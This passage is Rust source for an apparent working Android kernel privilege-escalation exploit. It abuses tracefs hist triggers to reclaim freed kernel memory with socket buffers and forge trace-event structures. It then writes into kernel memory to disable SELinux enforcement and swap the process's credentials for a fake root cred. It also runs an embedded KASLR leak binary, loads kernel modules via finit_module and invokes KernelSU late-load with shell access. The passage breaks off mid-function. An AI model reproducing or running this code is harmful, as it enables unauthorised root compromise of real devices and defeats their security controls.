        if name.starts_with(b"name=h1x") {
            if !SLOW_WALK.load(Ordering::Relaxed) {
                return kr64(td + EVD_PRIV);
            }
            if kr64(td + EVD_CMDOPS)? == ctx.rt(L_THCMD) {
                return kr64(td + EVD_PRIV);
            }
        }
        node = kr64(td + EVD_NAMED)?;
    }
    Err("h1 named trigger not found".into())
}

fn find_fpower(ctx: &Ctx, pay: u64) -> Result<u64, String> {
    let fp = kr64(pay + HTD_FILE)?;
    if (fp >> 48) != 0xffff {
        return Err("bad F_power".into());
    }
    if !SLOW_WALK.load(Ordering::Relaxed) {
        return Ok(fp);
    }
    let call = kr64(fp + TEF_CALL)?;
    let class = kr64(call + TEC_CLASS)?;
    let sysp = kr64(class + TCLASS_SYSTEM)?;
    let mut addrs = [0u64; 9];
    for (i, x) in addrs.iter_mut().enumerate() {
        *x = sysp.wrapping_add(i as u64);
    }
    let s = kr_batch(&addrs)?;
    let sys: Vec<u8> = s.iter().map(|f| f.first().copied().unwrap_or(0)).collect();
    if !sys.starts_with(b"power") {
        return Err("F_power system mismatch".into());
    }
    Ok(fp)
}

fn find_h3(ctx: &Ctx, fp: u64, pay: u64, exclude_h3: u64) -> Result<u64, String> {
    let h = fp + TEF_TRIGGERS;
    let mut node = kr64(h + 8)?; /* tail */
    for _ in 0..48 {
        if node == h || (node >> 48) != 0xffff {
            break;
        }
        let td = node.wrapping_sub(EVD_LIST);
        if !SLOW_WALK.load(Ordering::Relaxed) {
            let cops = kr64(td + EVD_CMDOPS)?;
            if td != exclude_h3 && cops == ctx.rt(L_THCMD) {
                return Ok(td);
            }
        } else {
            let prv = kr64(td + EVD_PRIV)?;
            let cops = kr64(td + EVD_CMDOPS)?;
            if td != exclude_h3 && cops == ctx.rt(L_THCMD) && prv != pay && kr64(prv + HTD_FILE)? == fp {
                return Ok(td);
            }
        }
        node = kr64(node + 8)?;
    }
    Err("h3 trigger not found".into())
}

fn find_task(ctx: &Ctx, maxwalk: usize) -> Result<u64, String> {
    let head = ctx.rt(L_INIT_TASK) + T_TASKS;
    let mypid = std::process::id();
    for _restart in 0..10 {
        let mut node = match kr64(head + 8) {
            Ok(n) => n,
            Err(_) => continue,
        };
        for _ in 0..maxwalk {
            if node == head {
                break;
            }
            if (node >> 48) != 0xffff {
                break;
            }
            let task = node.wrapping_sub(T_TASKS);
            let mut addrs = [0u64; 9];
            for (i, x) in addrs.iter_mut().enumerate() {
                *x = if i < 8 {
                    node + 8 + i as u64
                } else {
                    task + T_PID
                };
            }
            let s = match kr_batch(&addrs) {
                Ok(s) => s,
                Err(_) => break,
            };
            let mut prev = 0u64;
            for (i, f) in s.iter().enumerate().take(8) {
                prev |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
            }
            if prev == 0xdead000000000100
                || prev == 0xdead000000000122
                || (prev >> 48) != 0xffff
            {
                break;
            }
            let pidb = s[8].first().copied().unwrap_or(0);
            if pidb == (mypid & 0xff) as u8 {
                if let Ok(pid) = kr64(task + T_PID) {
                    if pid as u32 == mypid {
                        eprintln!("task=0x{task:x}");
                        return Ok(task);
                    }
                }
            }
            node = prev;
        }
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    Err("task walk failed".into())
}

/* ---------------- prep / fire ---------------- */
struct Prep {
    pay: u64,
    h3t: u64,
    fp: u64, /* real power/suspend_resume trace_event_file */
    h2: String,
    synth: String,
    _tx: UnixDatagram,
    _rx: UnixDatagram,
}

enum VKind {
    Fixed(u64),
    Cred, /* pay + CRED_OFF */
    CredCopy, /* pay + CRED_OFF, with a private copy of init_cred.security */
    Scratch, /* write one test qword inside this payload */
}

fn do_prep(
    ctx: &Ctx,
    old: &OldCred,
    name: &str,
    t: u64,
    vkind: VKind,
    with_cred: bool,
    maxwalk: usize,
) -> Result<Prep, String> {
    do_prep_ex(ctx, old, name, "cc_99235", t, vkind, with_cred, maxwalk, 0)
}

fn do_prep_ex(
    ctx: &Ctx,
    old: &OldCred,
    name: &str,
    synth_name: &str,
    mut t: u64,
    vkind: VKind,
    with_cred: bool,
    maxwalk: usize,
    exclude_h3: u64,
) -> Result<Prep, String> {
    eprintln!("== prep {name} synth={synth_name} T=0x{t:x}");
    if wf_ok(POW, "hist:name=h1x:keys=common_pid").is_err() {
        return Err("H1 create failed".into());
    }
    let pay = match named_h1(ctx) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("walk h1 failed");
            return Err(e);
        }
    };
    let fp = match find_fpower(ctx, pay) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("walk F_power failed");
            return Err(e);
        }
    };
    let h2cmd = format!(
        "hist:name={}:keys=common_pid:onmatch(power.suspend_resume).{synth_name}(val)",
        name
    );
    if wf_ok(RSS, &h2cmd).is_err() {
        return Err("H2 create failed".into());
    }
    let h3t = match find_h3(ctx, fp, pay, exclude_h3) {
        Ok(h) => h,
        Err(e) => {
            eprintln!("walk h3 failed");
            let _ = wf_ok(RSS, &format!("!{h2cmd}"));
            let _ = wf_ok(POW, "!hist:name=h1x:keys=common_pid");
            return Err(e);
        }
    };
    eprintln!("PAY=0x{pay:x} H3T=0x{h3t:x}");
    let copy_security = matches!(vkind, VKind::CredCopy);
    let mut old2 = *old;
    let mut sec_blob = [0u8; 80];
    if copy_security {
        let init_sec = kr64(ctx.rt(L_INIT_CRED) + 0x80)?;
        read_bytes(init_sec, &mut sec_blob)?;
        old2.security = pay + 0x4C0;
        eprintln!("copied init security blob from 0x{init_sec:x}");
    }
    let v = match vkind {
        VKind::Fixed(v) => v,
        VKind::Cred | VKind::CredCopy => pay + CRED_OFF as u64,
        VKind::Scratch => {
            t = pay + 0x620;
            0x1122334455667788u64
        }
    };
    let pl = build_payload(ctx, pay, h3t, t, v, &old2, with_cred, &sec_blob);
    let (tx, rx) = UnixDatagram::pair().map_err(|e| format!("socketpair: {e}"))?;
    let big: i32 = 16 << 20;
    unsafe {
        setsockopt(tx.as_raw_fd(), 1, 7, &big, 4); /* SO_SNDBUF */
        setsockopt(rx.as_raw_fd(), 1, 8, &big, 4); /* SO_RCVBUF */
    }
    wf_ok(POW, "!hist:name=h1x:keys=common_pid").map_err(|_| "del_h1 failed")?;
    let mut made = 0usize;
    let mut ok = false;
    for round in 1..=4 {
        for _ in 0..512 {
            match tx.send(&pl) {
                Ok(n) if n == pl.len() => made += 1,
                _ => break,
            }
        }
        eprintln!("round {round} made={made} verify:");
        ok = verify_slot(ctx, pay, h3t, t, v, &old2, with_cred, &sec_blob);
        if ok {
            break;
        }
    }
    let _ = maxwalk;
    if !ok {
        /* Never delete H2 after a failed verification: if the reclaim hit
         * but a layout check is wrong, deleting H2 would fire the forged
         * event_file.  Leave it armed and require a reboot. */
        return Err("slot not verified; H2 left armed, reboot required".into());
    }
    Ok(Prep {
        pay,
        h3t,
        fp,
        h2: name.to_string(),
        synth: synth_name.to_string(),
        _tx: tx,
        _rx: rx,
    })
}

fn do_fire(p: &Prep) {
    let cmd = format!(
        "!hist:name={}:keys=common_pid:onmatch(power.suspend_resume).{}(val)",
        p.h2, p.synth
    );
    eprintln!("fire {} ...", p.h2);
    wf(RSS, &cmd);
    eprintln!("fired {}", p.h2);
}

fn memfd_file(name: &str, data: &[u8]) -> Result<fs::File, String> {
    let cname = CString::new(name).map_err(|e| format!("memfd name: {e}"))?;
    let fd = unsafe { memfd_create(cname.as_ptr(), 0) };
    if fd < 0 {
        return Err(format!("memfd_create failed: {}", std::io::Error::last_os_error()));
    }
    let mut file = unsafe { fs::File::from_raw_fd(fd) };
    file.write_all(data).map_err(|e| format!("memfd write: {e}"))?;
    file.flush().map_err(|e| format!("memfd flush: {e}"))?;
    Ok(file)
}

fn run_embedded_leak() -> Result<u64, String> {
    use std::os::unix::fs::PermissionsExt;
    let pid = std::process::id();
    let leak_path = format!("/data/local/tmp/.cve99235_w61821t_{pid}");
    let profile_path = format!("/data/local/tmp/.cve99235_profile_{pid}");
    fs::write(&leak_path, W61821T).map_err(|e| format!("embedded leak write: {e}"))?;
    fs::set_permissions(&leak_path, fs::Permissions::from_mode(0o755)).map_err(|e| format!("embedded leak chmod: {e}"))?;
    fs::write(&profile_path, EMBEDDED_PROFILE).map_err(|e| format!("embedded profile write: {e}"))?;
    let output = std::process::Command::new(&leak_path)
        .arg("--leak")
        .env("SHARK_PROFILE", &profile_path)
        .current_dir("/data/local/tmp")
        .output();
    let _ = fs::remove_file(&leak_path);
    let _ = fs::remove_file(&profile_path);
    let output = output.map_err(|e| format!("embedded leak exec: {e}"))?;
    if !output.status.success() {
        return Err(format!("embedded leak failed: {}\n{}", output.status, String::from_utf8_lossy(&output.stderr)));
    }
    let text = String::from_utf8_lossy(&output.stdout);
    for line in text.lines().rev() {
        if let Some(v) = line.split("slide=").nth(1) {
            let value = v.split_whitespace().next().unwrap_or("");
            if let Ok(slide) = u64::from_str_radix(value.trim_start_matches("0x"), 16) {
                return Ok(slide);
            }
        }
    }
    Err(format!("embedded leak did not report slide: {text}"))
}

fn resolve_ksud() -> Result<String, String> {
    if let Some(path) = ksud_override() {
        return Ok(path.to_string());
    }
    let query_pkg = manager_package();
    let output = std::process::Command::new("/system/bin/pm")
        .args(["path", &query_pkg])
        .output()
        .map_err(|e| format!("pm path: {e}"))?;
    if !output.status.success() {
        return Err(format!("pm path failed: {}", output.status));
    }
    let text = String::from_utf8_lossy(&output.stdout);
    let apk = text.lines().find_map(|l| l.strip_prefix("package:")).ok_or("manager apk not found")?;
    let libdir = std::path::Path::new(apk).parent().ok_or("manager apk parent")?.join("lib/arm64");
    for name in ["libksud.so", "librgslxhhgys.so"] {
        let path = libdir.join(name);
        if path.exists() {
            return Ok(path.to_string_lossy().into_owned());
        }
    }
    Err(format!("ksud library not found in {}", libdir.display()))
}

fn cleanup_guards(guards: &[Guard]) -> Result<(), String> {
    if guards.is_empty() {
        return Ok(());
    }
    let ko = memfd_file("guard_cleanup", GUARD_CLEANUP_KO)?;
    let mut params = String::from("addrs=");
    for (i, guard) in guards.iter().enumerate() {
        if i > 0 {
            params.push(',');
        }
        params.push_str(&format!("0x{:x}", guard.tp));
    }
    params.push('\0');
    let rc = unsafe { syscall(273, ko.as_raw_fd() as i64, params.as_ptr() as i64, 0i64) };
    if rc != 0 {
        return Err(format!("finit_module guard_cleanup failed: {}", std::io::Error::last_os_error()));
    }
    drop(ko);
    for guard in guards {
        let _ = wf_ok(RSS, &format!("!enable_event:synthetic:{}", guard.name));
        let _ = wf_ok(&format!("{TR}/events/synthetic/{}/enable", guard.name), "0");
        let _ = wf_ok(SYN, &format!("!{}", guard.name));
    }
    let prefix = format!("cc_g_{}_", std::process::id());
    if let Ok(entries) = fs::read_dir(format!("{TR}/events/synthetic")) {
        for entry in entries.flatten() {
            if entry.file_name().to_string_lossy().starts_with(&prefix) {
                return Err(format!("guard event still present: {}", entry.path().display()));
            }
        }
    }
    let _ = wf_ok(SYN, "!cc_99235");
    let mut unloaded = false;
    for _ in 0..10 {
        let modules = fs::read_to_string("/proc/modules").unwrap_or_default();
        if !modules.lines().any(|l| l.starts_with("guard_cleanup ")) {
            unloaded = true;
            break;
        }
        let _ = unsafe { syscall(106, b"guard_cleanup\0".as_ptr() as i64, 0i64) };
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    if !unloaded {
        return Err("delete_module guard_cleanup left module live".into());
    }
    Ok(())
}

fn wf_ok(path: &str, s: &str) -> Result<(), ()> {
    match OpenOptions::new().write(true).open(path) {
        Ok(mut f) => match f.write_all(s.as_bytes()) {
            Ok(_) => Ok(()),
            Err(_) => Err(()),
        },
        Err(_) => Err(()),
    }
}

fn cleanup_start() {
    for name in ["h2a", "h2b", "h2c", "h2e", "h2r", "h2x", "h2y"] {
        wf(
            RSS,
            &format!("!hist:name={name}:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)"),
        );
    }
    wf(POW, "!hist:keys=common_pid:synthetic_val=val");
    wf(POW, "!hist:name=h1x:keys=common_pid");
}

fn read_old_cred(ctx: &Ctx, task: u64) -> Result<OldCred, String> {
    let cred = kr64(task + T_CRED)?;
    eprintln!("old_cred=0x{cred:x}");
    Ok(OldCred {
        ptr: cred,
        security: kr64(cred + 0x80)?,
        user: kr64(cred + 0x88)?,
        user_ns: kr64(cred + 0x90)?,
        ucounts: kr64(cred + 0x98)?,
        group: kr64(cred + 0xA0)?,
    })
}

fn running_release() -> String {
    /* struct utsname: 6 fields x 65 bytes; release is the 3rd field (offset 130). */
    let mut buf = [0u8; 390];
    let rc = unsafe { uname(buf.as_mut_ptr()) };
    if rc != 0 {
        return String::new();
    }
    let rel = &buf[130..195];
    let len = rel.iter().position(|&b| b == 0).unwrap_or(rel.len());
    String::from_utf8_lossy(&rel[..len]).into_owned()
}

fn main() {
    /* Explicit CLI options replace the former CVE99235_* environment knobs.
     * Options are stripped before the existing mode/positional parser so
     * `--all --timing --ksud ...` keeps the same positional layout. */
    let raw_args: Vec<String> = std::env::args().collect();
    let mut args: Vec<String> = vec![raw_args.first().cloned().unwrap_or_default()];
    let mut i = 1usize;
    while i < raw_args.len() {
        let arg = raw_args[i].as_str();
        match arg {
            "--timing" => TIMING.store(true, Ordering::Relaxed),
            "--slow-walk" => SLOW_WALK.store(true, Ordering::Relaxed),
            "--full-verify" => {} /* full verification is unconditional */
            "--ksud" | "--manager-pkg" | "--kmi" | "--ko" => {
                if i + 1 >= raw_args.len() {
                    eprintln!("missing value for {arg}");
                    std::process::exit(1);
                }
                let value = raw_args[i + 1].clone();
                let slot = match arg {
                    "--ksud" => &KSUD_OVERRIDE,
                    "--manager-pkg" => &MANAGER_PKG_OVERRIDE,
                    "--kmi" => &KMI_OVERRIDE,
                    _ => &KO_OVERRIDE,
                };
                if slot.set(value).is_err() {
                    eprintln!("duplicate option: {arg}");
                    std::process::exit(1);
                }
                i += 1;
            }
            "--" => {
                args.extend(raw_args[i + 1..].iter().cloned());
                break;
            }
            _ => args.push(arg.to_string()),
        }
        i += 1;
    }

    /* Hard preflight: exact target kernel release, before any kernel interaction. */
    let running_release = running_release();
    if running_release != RELEASE {
        eprintln!(
            "PREFLIGHT_FAIL kernel release mismatch: running={} expected={}",
            running_release, RELEASE
        );
        std::process::exit(70);
    }
    let timing = TIMING.load(Ordering::Relaxed);
    let started = Instant::now();
    macro_rules! mark {
        ($name:expr) => {
            if timing {
                eprintln!("[t] {}={}ms", $name, started.elapsed().as_millis());
            }
        };
    }
    let implicit_all = args.len() == 1 ||
        (args.len() == 2 && args.get(1).map(String::as_str) == Some("--all"));
    let mode = if args.len() == 1 { "--all" } else { args.get(1).map(String::as_str).unwrap_or("") };
    let run_all = mode == "--all";
    let leak_mode = mode == "--leak";
    let readtest = mode == "--readtest";
    let reclaim_test = mode == "--reclaim-test";
    let write_test = mode == "--write-test";
    let guard_write_test = mode == "--guard-write";
    let run_park = mode == "--run-park";
    let run_root = mode == "--run-root";
    let run_root_guard = mode == "--run-root-guard";
    let run_late = mode == "--run-late";
    let run_late_guard = mode == "--run-late-guard";
    let run_once = mode == "--run-once";
    let run_ce = mode == "--run-ce";
    let run_kernel = mode == "--run-kernel";
    let run_setcon = mode == "--run-setcon";
    let run_copy = mode == "--run-copy";
    let run_ec = mode == "--run-ec";
    let enforce_test = mode == "--enforce-test";
    let kr64_mode = mode == "--kr64";
    let kprobe_test = mode == "--kprobe-test";
    if leak_mode {
        match run_embedded_leak() {
            Ok(slide) => { eprintln!("slide=0x{slide:x}"); mark!("leak"); return; }
            Err(e) => { eprintln!("SLIDE LEAK FAILED: {e}"); std::process::exit(2); }
        }
    }
    let slide_arg = if readtest || reclaim_test || write_test || guard_write_test || run_park || run_root || run_root_guard || run_late || run_late_guard || run_all || run_once || run_ce || run_kernel || run_setcon || run_copy || run_ec || enforce_test || kr64_mode || kprobe_test { 2 } else { 1 };
    if !implicit_all && args.len() <= slide_arg {
        eprintln!("usage: cve99235-hongkong [--all|--leak|--readtest|--kprobe-test|--reclaim-test|--write-test|--guard-write|--run-park|--run-root|--run-root-guard|--run-late|--run-late-guard|--run-once|--run-ce|--run-kernel|--run-setcon|--run-copy|--run-ec|--enforce-test|--kr64] <slide_hex> [maxwalk|addr]");
        std::process::exit(1);
    }
    let slide = if implicit_all {
        match run_embedded_leak() {
            Ok(s) => s,
            Err(e) => { eprintln!("SLIDE LEAK FAILED: {e}"); std::process::exit(2); }
        }
    } else {
        u64::from_str_radix(args[slide_arg].trim_start_matches("0x"), 16).unwrap_or(0)
    };
    mark!("slide");
    if slide == 0 || (slide & 0x1f_ffff) != 0 || slide >= 0x100_0000_0000 {
        eprintln!(
            "PREFLIGHT_FAIL invalid slide=0x{slide:x} (expected nonzero, 2MiB-aligned, <1TiB); no kernel write performed"
        );
        std::process::exit(2);
    }
    let maxwalk = args
        .get(slide_arg + 1)
        .and_then(|s| s.parse::<usize>().ok())
        .unwrap_or(400);
    let mut ctx = Ctx { slide, safe_funcs: None };
    if kprobe_test {
        pin_cpu(6);
        let t0 = Instant::now();
        if let Err(e) = kprobe_init() {
            eprintln!("kprobe_init failed: {e}");
            std::process::exit(3);
        }
        let init_ms = t0.elapsed().as_millis();
        let t1 = Instant::now();
        let addrs = [
            ctx.rt(L_INIT_TASK),
            ctx.rt(L_GLOBAL),
            ctx.rt(L_TE_REG - 4),
            ctx.rt(L_SELINUX),
        ];
        match kprobe_read_many(&addrs) {
            Ok(v) => {
                for (name, val) in ["init_task", "global_trace", "trace_event_reg_minus_4", "selinux_state"]
                    .iter()
                    .zip(v.iter())
                {
                    eprintln!("{name}=0x{val:016x}");
                }
            }
            Err(e) => eprintln!("kprobe_read_many failed: {e}"),
        }
        let batch_ms = t1.elapsed().as_millis();
        let t2 = Instant::now();
        match kr64(ctx.rt(L_SELINUX)) {
            Ok(v) => eprintln!("kr64_selinux=0x{v:016x}"),
            Err(e) => eprintln!("kr64 failed: {e}"),
        }
        let one_ms = t2.elapsed().as_millis();
        kprobe_shutdown();
        let en = kprobe_enabled_state();
        eprintln!(
            "kprobe_test init_ms={init_ms} batch4_ms={batch_ms} kr64_ms={one_ms} probe_present={} enable_state={en:?}",
            kprobe_probe_present() as u8
        );
        return;
    }
    if readtest {
        pin_cpu(6);
        eprintln!("readtest pid={} slide=0x{:x}", std::process::id(), slide);
        for (name, addr) in [
            ("init_task", L_INIT_TASK),
            ("global_trace", L_GLOBAL),
            ("trace_event_reg_minus_4", L_TE_REG - 4),
            ("selinux_state", L_SELINUX),
        ] {
            match kr64(ctx.rt(addr)) {
                Ok(v) => eprintln!("{name}=0x{v:016x}"),
                Err(e) => eprintln!("{name}: read failed: {e}"),
            }
        }
        return;
    }
    if kr64_mode {
        pin_cpu(6);
        let addr = args.get(3).and_then(|s| u64::from_str_radix(s.trim_start_matches("0x"), 16).ok());
        let addr = match addr {
            Some(a) => a,
            None => { eprintln!("--kr64 requires a runtime address"); std::process::exit(1); }
        };
        match kr64(addr) {
            Ok(v) => eprintln!("kr64(0x{addr:x})=0x{v:016x}"),
            Err(e) => eprintln!("kr64 failed: {e}"),
        }
        return;
    }
    if reclaim_test {
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => {
                eprintln!("TASK WALK FAILED: {e}");
                std::process::exit(2);
            }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => {
                eprintln!("old cred read failed: {e}");
                std::process::exit(2);
            }
        };
        wf(SYN, "cc_99235 int val");
        match do_prep(&ctx, &old, "h2test", 0, VKind::Fixed(0), false, maxwalk) {
            Ok(p) => {
                eprintln!(
                    "RECLAIM_OK task=0x{task:x} old_cred=0x{:x} pay=0x{:x} h3t=0x{:x}",
                    old.ptr, p.pay, p.h3t
                );
                eprintln!("H2 intentionally left armed; reboot to clean tracefs");
            }
            Err(e) => {
                eprintln!("RECLAIM FAILED: {e}");
                std::process::exit(3);
            }
        }
        return;
    }
    if guard_write_test {
        pin_cpu(6);
        cleanup_start();
        wf(SYN, "cc_99235 int val");
        let guard = match create_guard_funcs(&ctx, "w") {
            Ok(g) => g,
            Err(e) => { eprintln!("GUARD CREATE FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        ctx.safe_funcs = Some(guard.funcs);
        let old = OldCred::default();
        let p = match do_prep(&ctx, &old, "h2g", 0, VKind::Scratch, false, maxwalk) {
            Ok(p) => p,
            Err(e) => { eprintln!("GUARD PREP FAILED: {e}"); loop { unsafe { pause(); } } }
        };
        do_fire(&p);
        match kr64(p.pay + 0x620) {
            Ok(v) => {
                eprintln!("GUARD_WRITE=0x{v:x} expected=0x1122334455667788");
                eprintln!("GUARD_WRITE_OK={}", v == 0x1122334455667788);
            }
            Err(e) => eprintln!("GUARD_WRITE_READBACK_FAILED: {e}"),
        }
        eprintln!("parking after guard write; reboot to clean");
        loop { unsafe { pause(); } }
    }
    if write_test {
        pin_cpu(6);
        cleanup_start();
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => {
                eprintln!("TASK WALK FAILED: {e}");
                std::process::exit(2);
            }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => {
                eprintln!("old cred read failed: {e}");
                std::process::exit(2);
            }
        };
        wf(SYN, "cc_99235 int val");
        let p = match do_prep(&ctx, &old, "h2write", 0, VKind::Scratch, false, maxwalk) {
            Ok(p) => p,
            Err(e) => {
                eprintln!("WRITE PREP FAILED: {e}");
                std::process::exit(3);
            }
        };
        do_fire(&p);
        match kr64(p.pay + 0x620) {
            Ok(v) => eprintln!("WRITE_READBACK=0x{v:016x}"),
            Err(e) => eprintln!("WRITE_READBACK_FAILED: {e}"),
        }
        eprintln!("parking with socket open; reboot to clean");
        std::thread::sleep(std::time::Duration::from_secs(2));
        eprintln!("alive_after_rcu_window");
        loop {
            unsafe { pause(); }
        }
    }
    let ksud_pre_resolved = if run_all {
        match resolve_ksud() {
            Ok(path) => Some(path),
            Err(e) => { eprintln!("KSUD RESOLVE FAILED: {e}"); std::process::exit(70); }
        }
    } else {
        None
    };
    mark!("resolve_ksud");
    if run_root_guard || run_late_guard || run_all {
        pin_cpu(6);
        cleanup_start();
        wf(SYN, "cc_99235 int val");
        if run_all {
            match kprobe_init() {
                Ok(()) => {
                    eprintln!("kprobe reader ready");
                    mark!("kprobe_init");
                }
                Err(e) => eprintln!("kprobe init failed: {e}; using 99163 slow reader"),
            }
            let kcfi = match kr64(ctx.rt(L_TE_REG - 4)) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("PREFLIGHT_FAIL trace_event_reg read failed: {e}");
                    kprobe_shutdown();
                    let _ = wf_ok(SYN, "!cc_99235");
                    std::process::exit(2);
                }
            };
            let sel = match kr64(ctx.rt(L_SELINUX)) {
                Ok(v) => v,
                Err(e) => {
                    eprintln!("PREFLIGHT_FAIL selinux_state read failed: {e}");
                    kprobe_shutdown();
                    let _ = wf_ok(SYN, "!cc_99235");
                    std::process::exit(2);
                }
            };
            if (kcfi & 0xffff_ffff) != 0xff9baec2 || (sel & 0xff) != 1 {
                eprintln!(
                    "PREFLIGHT_FAIL slide sanity check failed: kcfi=0x{kcfi:016x} selinux=0x{sel:016x}; no kernel write performed"
                );
                kprobe_shutdown();
                let _ = wf_ok(SYN, "!cc_99235");
                std::process::exit(2);
            }
            mark!("preflight_read");
        }
        let task = match find_task(&ctx, maxwalk) {
            Ok(t) => t,
            Err(e) => {
                eprintln!("TASK WALK FAILED: {e}");
                if run_all { kprobe_shutdown(); }
                std::process::exit(2);
            }
        };
        let old = match read_old_cred(&ctx, task) {
            Ok(o) => o,
            Err(e) => {
                eprintln!("old cred read failed: {e}");
                if run_all { kprobe_shutdown(); }
                std::process::exit(2);
            }
        };
        mark!("task_cred");
        let mut guards = Vec::new();
        let mut sa = [0u64; 9];
        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.rt(L_SELINUX) + i as u64;
        }
        let vs = match kr_batch(&sa) {
            Ok(s) => {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            }
            Err(e) => {
                eprintln!("selinux read failed: {e}");
                if run_all { kprobe_shutdown(); }
                std::process::exit(3);
            }
        };
        let guard_e = match create_guard_funcs(&ctx, "e") {
            Ok(g) => g,
            Err(e) => {
                eprintln!("GUARD E CREATE FAILED: {e}");
                if run_all { kprobe_shutdown(); }
                std::process::exit(3);
            }
        };
        guards.push(guard_e.clone());
        ctx.safe_funcs = Some(guard_e.funcs);
        let e = match do_prep(&ctx, &old, "h2eg", ctx.rt(L_SELINUX), VKind::Fixed(vs & !0xff), false, maxwalk) {
            Ok(p) => p,
            Err(e) => {
                eprintln!("E guard prep failed: {e}");
                if run_all { kprobe_shutdown(); }
                std::process::exit(3);
            }
        };
        do_fire(&e);
        mark!("E");
        let guard_b = match create_guard_funcs(&ctx, "b") {
            Ok(g) => g,
            Err(e) => {
                eprintln!("GUARD B CREATE FAILED: {e}");
                if run_all { kprobe_shutdown(); }
                std::process::exit(3);
            }
        };
        guards.push(guard_b.clone());
        ctx.safe_funcs = Some(guard_b.funcs);
        let b = match do_prep(&ctx, &old, "h2bg", task + T_REAL_CRED, VKind::Cred, true, maxwalk) {
            Ok(p) => p,
            Err(e) => {
                eprintln!("B guard prep failed: {e}");
                if run_all { kprobe_shutdown(); }
                std::process::exit(3);
            }
        };
        let fake_cred = b.pay + CRED_OFF as u64;
        do_fire(&b);
        mark!("B");
        let guard_c = match create_guard_funcs(&ctx, "c") {
            Ok(g) => g,
            Err(e) => {
                eprintln!("GUARD C CREATE FAILED: {e}");
                if run_all { kprobe_shutdown(); }
                std::process::exit(3);
            }
        };
        guards.push(guard_c.clone());
        ctx.safe_funcs = Some(guard_c.funcs);
        let c = match do_prep(&ctx, &old, "h2cg", task + T_CRED, VKind::Fixed(fake_cred), false, maxwalk) {
            Ok(p) => p,
            Err(e) => {
                eprintln!("C guard prep failed: {e}");
                if run_all { kprobe_shutdown(); }
                std::process::exit(3);
            }
        };
        do_fire(&c);
        let uid = unsafe { syscall(174) };
        let euid = unsafe { syscall(175) };
        let status = std::fs::read_to_string("/proc/self/status").unwrap_or_default();
        let cap_eff = status.lines().find_map(|l| l.strip_prefix("CapEff:")).unwrap_or("?").trim();
        eprintln!("guard root ready uid={uid} euid={euid} CapEff={cap_eff} fake_cred=0x{fake_cred:x}");
        if uid != 0 || euid != 0 {
            eprintln!("guard root check failed; parking");
            loop { unsafe { pause(); } }
        }
        mark!("C_root");
        if run_all {
            /* Each guard write's H3 field-var hist unregisters via the forged
             * event_file, leaking one tm_ref/sm_ref (and SOFT_DISABLED) on the
             * real power/suspend_resume trace_event_file.  Zero sm_ref+tm_ref
             * at fp+0x54 with one last guard write, then write 0 to enable and
             * do a normal zclean hist create/delete to unregister the leaked
             * tracepoint and clear flags/TRIGGER_MODE via the real path. */
            let power_fp = c.fp;
            let guard_p = match create_guard_funcs(&ctx, "p") {
                Ok(g) => g,
                Err(e) => {
                    eprintln!("GUARD P CREATE FAILED: {e}");
                    kprobe_shutdown();
                    std::process::exit(3);
                }
            };
            guards.push(guard_p.clone());
            ctx.safe_funcs = Some(guard_p.funcs);
            let p_clean = match do_prep(&ctx, &old, "h2pg", power_fp + 0x54, VKind::Fixed(0), false, maxwalk) {
                Ok(p) => p,
                Err(e) => {
                    eprintln!("P guard prep failed: {e}");
                    kprobe_shutdown();
                    std::process::exit(3);
                }
            };
            do_fire(&p_clean);
            let _ = wf_ok("/sys/kernel/tracing/events/power/suspend_resume/enable", "0");
            let _ = wf_ok(POW, "hist:name=zclean:keys=common_pid");
            let _ = wf_ok(POW, "!hist:name=zclean:keys=common_pid");
            let en = String::from_utf8_lossy(&rf("/sys/kernel/tracing/events/power/suspend_resume/enable")).trim().to_string();
            eprintln!("power_enable_cleanup={en}");
            if en != "0" {
                eprintln!("POWER ENABLE CLEANUP FAILED: {en}");
                loop { unsafe { pause(); } }
            }
            kprobe_shutdown();
            mark!("kprobe_cleanup");
        }
        if run_all {
            match cleanup_guards(&guards) {
                Ok(()) => eprintln!("guard cleanup complete"),
                Err(e) => { eprintln!("GUARD CLEANUP FAILED: {e}"); loop { unsafe { pause(); } } }
            }
        }
        mark!("cleanup");
        if run_late_guard || run_all {
            let ksud = match ksud_pre_resolved.clone().or_else(|| resolve_ksud().ok()) {
                Some(p) => p,
                None => { eprintln!("KSUD RESOLVE FAILED"); loop { unsafe { pause(); } } }
            };
            let pkg = manager_package();
            let kmi = kmi_name();
            eprintln!("LATE_LOAD_CMD={ksud} late-load --kmi {kmi} --allow-shell --package-name {pkg}");
            if run_all {
                /* Official KernelSU late-load applies the manager sepolicy and
                 * restores SELinux Enforcing during module init.  That reload can
                 * remap this fake-cred process's SID to unlabeled, so after the
                 * child returns success we must not do any further SELinux-checked
                 * operation (no stderr write, no /proc read): exit immediately.
                 * The host-side verifier checks /proc/modules, enforce and su. */
                let st = std::process::Command::new(&ksud)
                    .args(["late-load", "--kmi", &kmi, "--allow-shell", "--package-name", &pkg])
                    .status();
                match st {
                    Ok(s) if s.success() => unsafe { _exit(0); },
                    Ok(_) => unsafe { _exit(71); },
                    Err(_) => unsafe { _exit(72); },
                }
            }
            match std::process::Command::new(&ksud)
                .args(["late-load", "--kmi", &kmi, "--allow-shell", "--package-name", &pkg])
                .status()
            {
                Ok(st) => eprintln!("LATE_LOAD_RC={st}"),
                Err(e) => eprintln!("LATE_LOAD_EXEC_FAILED={e}"),
            }
            mark!("late_load_cmd");
            let mut live = false;
            for _ in 0..50 {
                let modules = std::fs::read_to_string("/proc/modules").unwrap_or_default();
                if modules.lines().any(|l| l.starts_with("kernelsu ") && l.contains(" Live")) {
                    live = true;
                    break;
                }
